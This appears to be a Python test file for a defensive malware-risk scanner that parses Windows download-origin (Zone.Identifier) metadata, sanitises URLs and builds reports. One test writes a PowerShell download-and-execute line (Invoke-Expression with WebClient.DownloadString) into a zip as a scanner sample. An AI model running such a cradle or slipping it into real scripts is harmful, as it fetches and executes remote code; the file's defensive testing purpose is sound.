from __future__ import annotations

import json
import os
import tempfile
import unittest
import zipfile
from pathlib import Path

from ironshield.cache import ScanCache
from ironshield.correlation import correlate_evidence
from ironshield.download_origin import (
    DownloadOriginAnalysisResult,
    DownloadOriginProvider,
    classify_path_context,
    inherited_archive_origin,
    sanitize_origin_url,
)
from ironshield.evidence import EvidenceItem, evidence_from_download_origin, evidence_from_scan_finding, normalize_path
from ironshield.models import DownloadOriginChain, ScanFinding, ScanSummary
from ironshield.reports import export_html, export_json, export_markdown
from ironshield.scanner import MalwareRiskScanner, ScannerConfig
from ironshield.workspace import WorkspaceStore


FIXTURES = Path(__file__).parent / "fixtures" / "download_origin"
SUBJECT = r"C:\Users\Example\Downloads\utility.zip"


class _FixedOriginProvider:
    def __init__(self, chain: DownloadOriginChain) -> None:
        self.chain = chain

    def analyze_path(self, path: Path) -> DownloadOriginAnalysisResult:
        chain = DownloadOriginChain.from_dict({**self.chain.to_dict(), "subject_path": str(path)})
        return DownloadOriginAnalysisResult("Parsed", chain.summary, chain=chain, source="test")


class DownloadOriginTests(unittest.TestCase):
    def setUp(self) -> None:
        self.provider = DownloadOriginProvider()

    def _chain(self, fixture: str = "internet.zone.txt", subject: str = SUBJECT) -> DownloadOriginChain:
        result = self.provider.parse_file(
            FIXTURES / fixture,
            subject_path=subject,
            analyzed_at="2026-07-15T00:00:00Z",
        )
        self.assertIsNotNone(result.chain, result.warnings)
        assert result.chain is not None
        return result.chain

    def test_internet_fixture_normalizes_zone_hosts_and_path_context(self) -> None:
        chain = self._chain()

        self.assertEqual(chain.zone_id, 3)
        self.assertEqual(chain.zone_name, "Internet")
        self.assertEqual(chain.origin_host, "downloads.example.test")
        self.assertEqual(chain.referrer_host, "portal.example.test")
        self.assertEqual(chain.path_context, "Downloads folder")
        self.assertEqual(chain.risk_score, 10)
        self.assertIn("Internet download-origin metadata", chain.summary)

    def test_url_secrets_query_and_fragment_are_not_retained(self) -> None:
        chain = self._chain()
        serialized = json.dumps(chain.to_dict())

        self.assertNotIn("fixture-only", serialized)
        self.assertNotIn("?", chain.host_url or "")
        self.assertNotIn("#", chain.host_url or "")
        self.assertTrue(any("query string was redacted" in warning for warning in chain.parse_warnings))

        url, host, warnings = sanitize_origin_url("https://user:pass@example.test/file.exe?token=secret", "HostUrl")
        self.assertEqual(url, "https://example.test/file.exe")
        self.assertEqual(host, "example.test")
        self.assertTrue(any("credentials were redacted" in warning for warning in warnings))
        self.assertNotIn("secret", json.dumps([url, warnings]))

    def test_missing_zone_is_preserved_as_context_with_warning(self) -> None:
        result = self.provider.parse_file(FIXTURES / "missing_zone.zone.txt", subject_path=SUBJECT)

        self.assertEqual(result.status, "Partial")
        self.assertIsNotNone(result.chain)
        assert result.chain is not None
        self.assertIsNone(result.chain.zone_id)
        self.assertEqual(result.chain.risk_score, 0)
        self.assertTrue(any("ZoneId was missing" in warning for warning in result.warnings))

    def test_malformed_fixture_never_crashes(self) -> None:
        result = self.provider.parse_file(FIXTURES / "malformed.zone.txt", subject_path=SUBJECT)

        self.assertEqual(result.status, "Malformed")
        self.assertIsNone(result.chain)
        self.assertGreaterEqual(len(result.warnings), 1)

    def test_empty_invalid_and_unknown_records_are_safe(self) -> None:
        for payload in ("", "[ZoneTransfer]\nZoneId=not-a-number\n", "\x00\x00garbage"):
            result = self.provider.parse_text(payload, subject_path=SUBJECT)
            self.assertIn(result.status, {"Malformed", "Partial"})

        unknown = self.provider.parse_file(FIXTURES / "unknown_fields.zone.txt", subject_path=SUBJECT)
        self.assertIsNotNone(unknown.chain)
        assert unknown.chain is not None
        raw = json.dumps(unknown.chain.raw_reference)
        self.assertIn("VendorPrivateValue", raw)
        self.assertNotIn("not-retained", raw)

    def test_restricted_zone_is_low_context_not_malware_verdict(self) -> None:
        chain = self._chain("restricted.zone.txt")

        self.assertEqual(chain.zone_id, 4)
        self.assertEqual(chain.severity, "Low")
        self.assertLess(chain.risk_score, 25)
        self.assertNotIn("malware", chain.summary.casefold())

    def test_path_context_classification_is_conservative(self) -> None:
        self.assertEqual(classify_path_context(r"C:\Users\Example\Downloads\file.exe"), "Downloads folder")
        self.assertEqual(classify_path_context(r"C:\Users\Example\Desktop\file.exe"), "Desktop")
        self.assertEqual(classify_path_context(r"C:\Users\Example\AppData\Local\Temp\file.exe"), "Temporary folder")
        self.assertIsNone(classify_path_context(r"C:\Work\file.exe"))

    def test_archive_members_inherit_an_explicit_contextual_chain(self) -> None:
        parent = self._chain()
        child = inherited_archive_origin(parent, SUBJECT + "!/tools/run.ps1")

        self.assertEqual(child.source, "archive_inheritance")
        self.assertEqual(child.archive_ancestors, [SUBJECT])
        self.assertEqual(child.origin_host, parent.origin_host)
        self.assertEqual(child.confidence, "contextual")
        self.assertTrue(any(link.kind == "archive_parent" for link in child.links))
        self.assertIn("does not prove", child.metadata["limitation"])

    def test_scanner_adds_origin_context_and_inherits_it_to_archive_children(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            archive = root / "utility.zip"
            with zipfile.ZipFile(archive, "w") as handle:
                handle.writestr("tools/run.ps1", "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/test')")
            scanner = MalwareRiskScanner(
                ScannerConfig(use_signature_check=False),
                cache=ScanCache(root / "cache.json"),
                download_origin_provider=_FixedOriginProvider(self._chain()),
            )

            finding = scanner.scan_file(archive)

        self.assertIsNotNone(finding.download_origin)
        self.assertIn("internet_downloaded", {reason.code for reason in finding.reasons})
        self.assertEqual(len(finding.children), 1)
        self.assertIsNotNone(finding.children[0].download_origin)
        assert finding.children[0].download_origin is not None
        self.assertEqual(finding.children[0].download_origin.archive_ancestors, [str(archive)])

    @unittest.skipUnless(os.name == "nt", "Zone.Identifier live adapter is Windows-only")
    def test_live_adapter_reads_a_sanitized_ntfs_fixture_without_admin(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            target = Path(tmp) / "sample.txt"
            target.write_text("safe fixture", encoding="utf-8")
            with open(f"{target}:Zone.Identifier", "w", encoding="utf-8") as handle:
                handle.write("[ZoneTransfer]\nZoneId=3\nHostUrl=https://downloads.example.test/sample.txt?token=redact\n")

            result = self.provider.analyze_path(target)

        self.assertIn(result.status, {"Parsed", "Partial"})
        self.assertIsNotNone(result.chain)
        assert result.chain is not None
        self.assertEqual(result.chain.host_url, "https://downloads.example.test/sample.txt")

    @unittest.skipUnless(os.name == "nt", "Zone.Identifier cache invalidation is Windows-only")
    def test_scan_cache_invalidates_when_zone_stream_changes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            target = root / "sample.txt"
            target.write_text("safe fixture", encoding="utf-8")
            with open(f"{target}:Zone.Identifier", "w", encoding="utf-8") as handle:
                handle.write("[ZoneTransfer]\nZoneId=3\n")
            scanner = MalwareRiskScanner(
                ScannerConfig(use_signature_check=False),
                cache=ScanCache(root / "cache.json"),
            )

            first = scanner.scan_file(target)
            cached = scanner.scan_file(target)
            with open(f"{target}:Zone.Identifier", "w", encoding="utf-8") as handle:
                handle.write("[ZoneTransfer]\nZoneId=4\nHostUrl=https://untrusted.example.test/sample.txt\n")
            refreshed = scanner.scan_file(target)

        self.assertFalse(first.cached)
        self.assertTrue(cached.cached)
        self.assertFalse(refreshed.cached)
        self.assertIsNotNone(refreshed.download_origin)
        assert refreshed.download_origin is not None
        self.assertEqual(refreshed.download_origin.zone_id, 4)

    def test_models_evidence_workspace_and_timeline_round_trip(self) -> None:
        chain = self._chain()
        restored = DownloadOriginChain.from_dict(chain.to_dict())
        self.assertEqual(restored.origin_host, chain.origin_host)

        finding = ScanFinding(
            path=SUBJECT,
            display_path=SUBJECT,
            sha256="a" * 64,
            size=100,
            file_type="archive",
            risk_score=20,
            risk_level="Low",
            download_origin=chain,
        )
        summary = ScanSummary(
            roots=[SUBJECT],
            findings=[finding],
            scanned_count=1,
            cached_count=0,
            started_at="2026-07-15T00:00:00Z",
            finished_at="2026-07-15T00:00:01Z",
            duration_seconds=1.0,
            total_count=1,
        )
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "workspace.json"
            workspace = WorkspaceStore(path)
            workspace.ingest_scan(summary)
            restored_workspace = WorkspaceStore(path)

        origins = [item for item in restored_workspace.evidence.values() if item.type == "DownloadOrigin"]
        self.assertEqual(len(origins), 1)
        self.assertEqual(origins[0].metadata["origin_host"], "downloads.example.test")
        self.assertTrue(any(entry.kind == "DownloadOrigin" for entry in restored_workspace.timeline_entries()))

    def test_origin_correlates_with_file_archive_parent_and_usn_path_without_attribution(self) -> None:
        chain = self._chain()
        origin = evidence_from_download_origin(chain, "run-1")
        file_item = evidence_from_scan_finding(
            ScanFinding(SUBJECT, SUBJECT, "b" * 64, 10, "archive", 0, "Clean"),
            "run-1",
        )
        change = EvidenceItem(
            id="change",
            type="FileChange",
            source_run_id="run-usn",
            title="Created",
            subject=SUBJECT,
            normalized_subject=normalize_path(SUBJECT),
            metadata={"path": SUBJECT, "normalized_path": normalize_path(SUBJECT)},
        )
        child_chain = inherited_archive_origin(chain, SUBJECT + "!/tools/run.ps1")
        child_origin = evidence_from_download_origin(child_chain, "run-1")

        links = correlate_evidence([origin, file_item, change, child_origin])
        relationships = {link.relationship for link in links}

        self.assertIn("download_origin_path", relationships)
        self.assertIn("download_origin_file_change_path", relationships)
        self.assertIn("archive_origin_parent", relationships)
        explanations = " ".join(link.explanation for link in links)
        self.assertIn("does not identify the downloader", explanations)
        self.assertIn("does not prove extraction", explanations)

    def test_reports_have_dedicated_origin_sections_and_limitations(self) -> None:
        chain = self._chain()
        finding = ScanFinding(SUBJECT, SUBJECT, "c" * 64, 10, "archive", 10, "Low", download_origin=chain)
        summary = ScanSummary(
            [SUBJECT],
            [finding],
            1,
            0,
            "2026-07-15T00:00:00Z",
            "2026-07-15T00:00:01Z",
            1.0,
            total_count=1,
        )
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            markdown = export_markdown(root / "report.md", summary).read_text(encoding="utf-8")
            html = export_html(root / "report.html", summary).read_text(encoding="utf-8")
            payload = json.loads(export_json(root / "report.json", summary).read_text(encoding="utf-8"))

        self.assertIn("## Download Origin Chains", markdown)
        self.assertIn("recorded URLs are never contacted", markdown)
        self.assertIn("<h2>Download Origin Chains</h2>", html)
        self.assertEqual(payload["download_origin_chains"]["chain_count"], 1)
        self.assertIn("not proof", payload["download_origin_chains"]["limitations"])

    def test_provider_source_is_read_only_local_and_has_no_network_client(self) -> None:
        source = (Path(__file__).parents[1] / "ironshield" / "download_origin.py").read_text(encoding="utf-8").casefold()
        for forbidden in ("requests.", "urlopen", "http.client", "socket.", "remove-item", "generic_write"):
            self.assertNotIn(forbidden, source)
        self.assertIn('open(stream_path, "rb")', source)

    def test_fixtures_are_sanitized(self) -> None:
        fixture_text = "\n".join(path.read_text(encoding="utf-8") for path in FIXTURES.iterdir())
        lowered = fixture_text.casefold()
        self.assertIn("example.test", lowered)
        self.assertNotRegex(lowered, r"[\\/]users[\\/]")
        self.assertNotIn("bearer ", lowered)
        self.assertNotIn("api_key", lowered)


if __name__ == "__main__":
    unittest.main()
